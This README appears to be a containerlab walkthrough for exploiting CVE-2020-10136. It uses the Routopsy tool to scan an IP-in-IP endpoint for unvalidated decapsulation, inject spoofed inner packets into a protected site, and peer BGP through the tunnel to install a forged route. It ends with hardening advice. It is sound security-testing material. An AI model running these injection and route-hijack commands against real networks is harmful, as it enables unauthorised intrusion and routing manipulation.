# IP-in-IP tunnel-injection walkthrough

Prove that an IP-in-IP tunnel endpoint decapsulates **unvalidated** IP-in-IP and
routes the inner packet into the network behind it (CVE-2020-10136, part of
CERT/CC VU#199397), from a host that is **not** the tunnel peer. This is the
IP-in-IP sibling of the GRE lab — the same decapsulate-and-route flaw, with no
GRE header or key on the wire.

## Topology

```
  site A behind r1                         site B behind r2 (victim)
   hostA 10.10.10.11                         hostB 10.20.20.11
      |                                          |
     r1 (FRR) --- underlay 172.31.31.0/24 --- r2 (FRR)
      |       IP-in-IP tun0 10.0.0.1 <-> .2        |
      |             OSPF over the tunnel           |
      +------------------ sw (L2) -----------------+
                           |
                     attacker 172.31.31.66  (on the underlay, not the peer)
```

`r1` and `r2` are a legitimate site-to-site pair: an IP-in-IP tunnel (`tun0`) over
the `172.31.31.0/24` underlay, OSPF riding the tunnel so the two sites reach each
other. The attacker sits on the underlay but is **not** `r1` — it has no tunnel.

The vulnerability is on `r2`: like the devices in CVE-2020-10136 it has the
catch-all `tunl0` fallback up and forwarding on, so it decapsulates IP-in-IP from
**any** source (not just its peer `r1`) and routes the inner packet onward.

## Run it

```bash
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
./deploy.sh          # loads the host ipip module, deploys the lab
```

Baseline — the legitimate tunnel works:

```bash
sudo docker exec clab-routopsyipip-r1 vtysh -c 'show ip ospf neighbor'   # 2.2.2.2 Full
sudo docker exec clab-routopsyipip-hostA ping -c2 10.20.20.11            # A -> B over the tunnel
```

## Scan — does r2 decapsulate unvalidated IP-in-IP?

```bash
sudo docker exec clab-routopsyipip-attacker \
  routopsy --ipip-scan 172.31.31.2 --interface eth1 --ipip-overlay 10.20.20.0/24 --scan-timeout 3
```

The attacker wraps an ICMP echo in an outer IPv4 header (proto 4) to `r2`, with the
**inner source set to its own address** and the inner destination a host in site B.
If `r2` decapsulates and routes, the echo reply comes back to the attacker
**un-encapsulated** — the proof:

```
[+]172.31.31.2 decapsulated our IP-in-IP - 10.20.20.1 replied

[+]172.31.31.2 decapsulates unvalidated IP-in-IP (CVE-2020-10136):
    inner target 10.20.20.1 -> 10.20.20.1 answered
    => you can inject inner packets into the network behind 172.31.31.2.
```

`--ipip-overlay` probes the likely hosts (`.1`/`.254`) of the subnet behind the
endpoint. With zero knowledge you can omit it — Routopsy then probes the endpoint
IP itself — or point `--ipip-inner-target` at a single internal IP.

## Inject into the far network (`--ipip-inject`)

Because `r2` decapsulates from a non-peer source, the attacker can inject any inner
packet into site B. With your own address as the inner source it round-trips — a
live foothold you can confirm with `--ipip-listen`:

```bash
sudo docker exec clab-routopsyipip-attacker \
  routopsy --ipip-inject 172.31.31.2 --interface eth1 \
           --ipip-inner-target 10.20.20.11 --ipip-count 3 --ipip-listen 3
# [+]Live foothold: 10.20.20.11 replied (3 reply/replies) -> 172.31.31.2
#    decapsulates and routes your traffic inward.
```

With `--ipip-spoof-src` you forge a **trusted internal** source — the packet appears
inside site B to originate from a host the segment trusts (one-way; replies route
to the forged address, not to you):

```bash
# Watch inside site B:
sudo docker exec clab-routopsyipip-hostB tcpdump -ni eth1 icmp &

sudo docker exec clab-routopsyipip-attacker \
  routopsy --ipip-inject 172.31.31.2 --interface eth1 \
           --ipip-inner-target 10.20.20.11 --ipip-spoof-src 10.0.0.9
```

hostB — inside a segment the attacker cannot route to — logs
`10.0.0.9 > 10.20.20.11: ICMP echo request`. Segmentation crossed with a crafted
frame, sourced from a spoofed internal address.

## Routing follow-through (`--ipip-connect`)

`inject` is scapy firing one-off packets. To let routopsy's **routing engine** act
through the endpoint, `--ipip-connect` gives the OS a real kernel IP-in-IP tunnel to
it and routes an internal target through that interface. In this lab `r2` is a site
gateway that also speaks **BGP on its internal side** (`10.20.20.1`, AS 65002) — a
routing plane the attacker can reach *only* through the decap.

```bash
# Bring up a kernel IP-in-IP tunnel to r2 and route its internal BGP IP through it:
sudo docker exec clab-routopsyipip-attacker \
  routopsy --ipip-connect 172.31.31.2 --interface eth1 --ipip-route 10.20.20.1/32
# [+]ropipip0 is up routing 10.20.20.1/32
```

Now peer BGP over it with routopsy's engine (or any BGP speaker bound to your
underlay address) — AS 65066, injecting `10.66.66.0/24`. The session's packets to
`10.20.20.1` go IP-in-IP→r2 (decapsulated inward); r2's replies return to your
underlay address un-encapsulated, which **TCP tolerates** (it matches on the
4-tuple, not the arrival interface). `r2` installs the injected route:

```bash
sudo docker exec clab-routopsyipip-r2 vtysh -c 'show ip route 10.66.66.0/24'
#   Known via "bgp", distance 20, ... Status: Installed
#   * 172.31.31.66, via eth1
```

So an attacker with nothing but IP reachability to a vulnerable IP-in-IP endpoint has
peered with an internal router it could never route to directly, and injected a
route. Tear the tunnel down with:

```bash
sudo docker exec clab-routopsyipip-attacker routopsy --ipip-connect 172.31.31.2 --ipip-disconnect
```

> **Why BGP, not OSPF.** The endpoint has no tunnel back to the attacker, so replies
> return un-encapsulated off the tunnel netdev. TCP-based BGP copes with that; OSPF's
> interface-bound multicast adjacency does not form across the asymmetric path.

```bash
./destroy.sh
```

## Next phases

6in4/SIT (IP protocol 41, inner IPv6, CVE-2025-23018) is the IPv6-inner member of
the same family — shipped as `--sit-scan` / `--sit-inject` with its own
[`playground/containerlab/sit/`](../sit/) lab.

## Preconditions (why a real endpoint may resist)

- You need IP reachability to the endpoint's IP-in-IP address.
- The endpoint must decapsulate without validating the tunnel source — the
  CVE-2020-10136 behaviour. A strict point-to-point tunnel bound to a specific
  `remote` peer rejects a third-party source; the permissive/fallback
  configurations (and many hardware implementations) do not.

## Hardening

- Bind IP-in-IP tunnels to a specific peer and **drop IP-in-IP from any other
  source** (per-tunnel source checks; disable the catch-all `tunl0` fallback).
- Filter IP protocol 4 at the perimeter to only the known tunnel peers.
- Prefer authenticated/encrypted tunnels (IPsec) over bare IP-in-IP.
- Enable reverse-path filtering so spoofed inner sources are dropped.

> Only probe and inject into endpoints you are authorised to test.
